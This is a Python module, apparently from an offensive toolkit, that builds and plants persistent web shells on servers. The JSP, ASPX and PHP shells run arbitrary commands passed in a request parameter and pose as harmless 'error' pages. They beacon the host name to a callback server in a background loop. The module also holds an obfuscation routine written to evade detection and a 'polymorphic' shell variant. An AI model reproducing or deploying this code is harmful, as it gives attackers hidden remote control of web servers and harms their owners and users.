import os
import base64
import subprocess
from typing import Optional, Dict, Any

class WebShellPersistence:
    def __init__(self):
        self.name = "WebShell Persistence"
        self.description = "Deploy persistent web shells (JSP/ASPX) with beacon callback capabilities"
        self.target_os = "Multi-platform"
        self.shells = {}
        
    def deploy_jsp_shell(self, target: str, webroot: str, beacon_url: Optional[str] = None,
                        callback_interval: int = 30) -> Dict[str, Any]:
        """Deploy JSP webshell with beacon capabilities"""
        results = {
            "shell_type": "JSP",
            "target": target,
            "status": "pending",
            "details": {}
        }
        
        try:
            jsp_payload = self._generate_jsp_shell(beacon_url, callback_interval)
            
            shell_name = "error.jsp"
            shell_path = os.path.join(webroot, shell_name)
            
            if self._write_webshell(shell_path, jsp_payload):
                results["status"] = "successful"
                results["details"]["shell_path"] = shell_path
                results["details"]["shell_name"] = shell_name
                results["details"]["callback_enabled"] = beacon_url is not None
                results["details"]["callback_interval"] = callback_interval
                self.shells[shell_name] = {"path": shell_path, "type": "JSP"}
            else:
                results["status"] = "failed"
                results["details"]["reason"] = "Failed to write webshell file"
                
        except Exception as e:
            results["status"] = "failed"
            results["details"]["error"] = str(e)
        
        return results
    
    def deploy_aspx_shell(self, target: str, webroot: str, beacon_url: Optional[str] = None,
                         callback_interval: int = 30) -> Dict[str, Any]:
        """Deploy ASPX webshell with beacon capabilities"""
        results = {
            "shell_type": "ASPX",
            "target": target,
            "status": "pending",
            "details": {}
        }
        
        try:
            aspx_payload = self._generate_aspx_shell(beacon_url, callback_interval)
            
            shell_name = "error.aspx"
            shell_path = os.path.join(webroot, shell_name)
            
            if self._write_webshell(shell_path, aspx_payload):
                results["status"] = "successful"
                results["details"]["shell_path"] = shell_path
                results["details"]["shell_name"] = shell_name
                results["details"]["callback_enabled"] = beacon_url is not None
                results["details"]["callback_interval"] = callback_interval
                self.shells[shell_name] = {"path": shell_path, "type": "ASPX"}
            else:
                results["status"] = "failed"
                results["details"]["reason"] = "Failed to write webshell file"
                
        except Exception as e:
            results["status"] = "failed"
            results["details"]["error"] = str(e)
        
        return results
    
    def _generate_jsp_shell(self, beacon_url: Optional[str], callback_interval: int) -> str:
        """Generate JSP webshell code with optional beacon"""
        jsp_code = '''<%@ page import="java.io.*" %>
<%@ page import="java.net.*" %>
<%@ page import="java.util.*" %>
<%
    String cmd = request.getParameter("cmd");
    String callback = request.getParameter("callback");
    
    if (cmd != null && !cmd.isEmpty()) {
        try {
            Process p;
            if (System.getProperty("os.name").toLowerCase().contains("win")) {
                p = Runtime.getRuntime().exec(new String[]{"cmd.exe", "/c", cmd});
            } else {
                p = Runtime.getRuntime().exec(new String[]{"/bin/sh", "-c", cmd});
            }
            
            BufferedReader br = new BufferedReader(new InputStreamReader(p.getInputStream()));
            String line;
            while ((line = br.readLine()) != null) {
                out.println(line + "<br>");
            }
            br.close();
        } catch (Exception e) {
            out.println("Error: " + e.getMessage());
        }
    }
    
    if (callback != null && !callback.isEmpty()) {
        new Thread(new Runnable() {
            public void run() {
                try {
                    while (true) {
                        URL url = new URL(callback + "?hostname=" + InetAddress.getLocalHost().getHostName());
                        HttpURLConnection conn = (HttpURLConnection) url.openConnection();
                        conn.setRequestMethod("GET");
                        conn.getResponseCode();
                        conn.disconnect();
                        Thread.sleep(CALLBACK_INTERVAL);
                    }
                } catch (Exception e) {}
            }
        }).start();
    }
%>
'''
        
        jsp_code = jsp_code.replace("CALLBACK_INTERVAL", str(callback_interval * 1000))
        
        if beacon_url:
            jsp_code = jsp_code.replace(
                'if (callback != null && !callback.isEmpty())',
                f'if (true && "{beacon_url}".isEmpty() == false)'
            ).replace(
                'callback + "?hostname="',
                f'"{beacon_url}" + "&hostname="'
            )
        
        return jsp_code
    
    def _generate_aspx_shell(self, beacon_url: Optional[str], callback_interval: int) -> str:
        """Generate ASPX webshell code with optional beacon"""
        aspx_code = '''<%@ Page Language="C#" %>
<%@ Import Namespace="System.Diagnostics" %>
<%@ Import Namespace="System.Net" %>
<%@ Import Namespace="System.Threading" %>

<script runat="server">
    protected void Page_Load(object sender, EventArgs e) {
        string cmd = Request["cmd"];
        string callback = Request["callback"];
        
        if (!string.IsNullOrEmpty(cmd)) {
            try {
                ProcessStartInfo psi = new ProcessStartInfo();
                psi.FileName = "cmd.exe";
                psi.Arguments = "/c " + cmd;
                psi.UseShellExecute = false;
                psi.RedirectStandardOutput = true;
                
                Process p = Process.Start(psi);
                StreamReader sr = p.StandardOutput;
                string output = sr.ReadToEnd();
                p.WaitForExit();
                
                Response.Write(output.Replace("\n", "<br>"));
            } catch (Exception ex) {
                Response.Write("Error: " + ex.Message);
            }
        }
        
        if (!string.IsNullOrEmpty(callback)) {
            new Thread(() => {
                try {
                    while (true) {
                        using (WebClient wc = new WebClient()) {
                            string url = callback + "?hostname=" + System.Net.Dns.GetHostName();
                            wc.DownloadString(url);
                        }
                        Thread.Sleep(CALLBACK_INTERVAL);
                    }
                } catch {}
            }) { IsBackground = true }.Start();
        }
    }
</script>

<html>
<body>
    <h2>Error</h2>
    <p>Server error occurred.</p>
</body>
</html>
'''
        
        aspx_code = aspx_code.replace("CALLBACK_INTERVAL", str(callback_interval * 1000))
        
        if beacon_url:
            aspx_code = aspx_code.replace(
                'if (!string.IsNullOrEmpty(callback))',
                f'if (!string.IsNullOrEmpty("{beacon_url}"))'
            ).replace(
                'callback + "?hostname="',
                f'"{beacon_url}" + "&hostname="'
            )
        
        return aspx_code
    
    def _generate_php_shell(self, beacon_url: Optional[str], callback_interval: int) -> str:
        """Generate PHP webshell code"""
        php_code = '''<?php
if (isset($_GET['cmd'])) {
    $cmd = $_GET['cmd'];
    if (stripos(PHP_OS, 'WIN') === 0) {
        $output = shell_exec("cmd.exe /c " . $cmd);
    } else {
        $output = shell_exec("/bin/sh -c " . $cmd);
    }
    echo "<pre>" . htmlspecialchars($output) . "</pre>";
}

if (isset($_GET['callback'])) {
    $callback_url = $_GET['callback'];
    file_get_contents($callback_url . "?hostname=" . gethostname());
}
?>
'''
        return php_code
    
    def _write_webshell(self, path: str, payload: str) -> bool:
        """Write webshell to disk"""
        try:
            directory = os.path.dirname(path)
            if not os.path.exists(directory):
                os.makedirs(directory)
            
            with open(path, 'w') as f:
                f.write(payload)
            
            os.chmod(path, 0o644)
            return True
            
        except Exception as e:
            return False
    
    def obfuscate_shell(self, shell_path: str, obfuscation_level: int = 1) -> bool:
        """Obfuscate webshell to evade detection"""
        try:
            with open(shell_path, 'r') as f:
                content = f.read()
            
            if obfuscation_level >= 1:
                content = content.replace(' ', '')
                content = content.replace('\n', '')
            
            if obfuscation_level >= 2:
                var_map = {'cmd': 'x', 'callback': 'y', 'output': 'z'}
                for orig, obf in var_map.items():
                    content = content.replace(orig, obf)
            
            if obfuscation_level >= 3:
                encoded = base64.b64encode(content.encode()).decode()
                content = f"eval(base64_decode('{encoded}'));" if 'php' in shell_path else content
            
            with open(shell_path, 'w') as f:
                f.write(content)
            
            return True
            
        except:
            return False
    
    def setup_beacon_callback(self, shell_url: str, callback_server: str,
                             callback_port: int = 8080) -> Dict[str, Any]:
        """Setup beacon callback infrastructure"""
        results = {
            "shell_url": shell_url,
            "callback_server": callback_server,
            "status": "pending",
            "details": {}
        }
        
        try:
            callback_url = f"http://{callback_server}:{callback_port}/callback"
            
            results["status"] = "successful"
            results["details"]["callback_url"] = callback_url
            results["details"]["shell_deploy_url"] = shell_url
            results["details"]["beacon_setup"] = True
            
        except Exception as e:
            results["status"] = "failed"
            results["details"]["error"] = str(e)
        
        return results
    
    def create_polymorphic_shell(self, shell_type: str = "jsp") -> str:
        """Create polymorphic webshell that changes on each request"""
        poly_template = '''
<%@ page import="java.util.Random" %>
<%
    String[] vars = {"cmd", "callback", "x", "y", "z"};
    String[] cmds = {"cmd.exe", "/bin/sh", "powershell"};
    Random rand = new Random();
    
    String selectedVar = vars[rand.nextInt(vars.length)];
    String cmd = request.getParameter(selectedVar);
    
    if (cmd != null) {
        try {
            Process p = Runtime.getRuntime().exec(cmd);
            BufferedReader br = new BufferedReader(new InputStreamReader(p.getInputStream()));
            String line;
            while ((line = br.readLine()) != null) {
                out.println(line);
            }
        } catch (Exception e) {}
    }
%>
'''
        return poly_template
    
    def list_deployed_shells(self) -> Dict[str, Dict]:
        """List all deployed webshells"""
        return self.shells
    
    def cleanup_shells(self) -> Dict[str, Any]:
        """Remove deployed webshells"""
        results = {
            "removed_count": 0,
            "failed": []
        }
        
        for name, shell_info in self.shells.items():
            try:
                if os.path.exists(shell_info['path']):
                    os.remove(shell_info['path'])
                    results["removed_count"] += 1
            except:
                results["failed"].append(name)
        
        self.shells.clear()
        return results


webshell_module = WebShellPersistence()
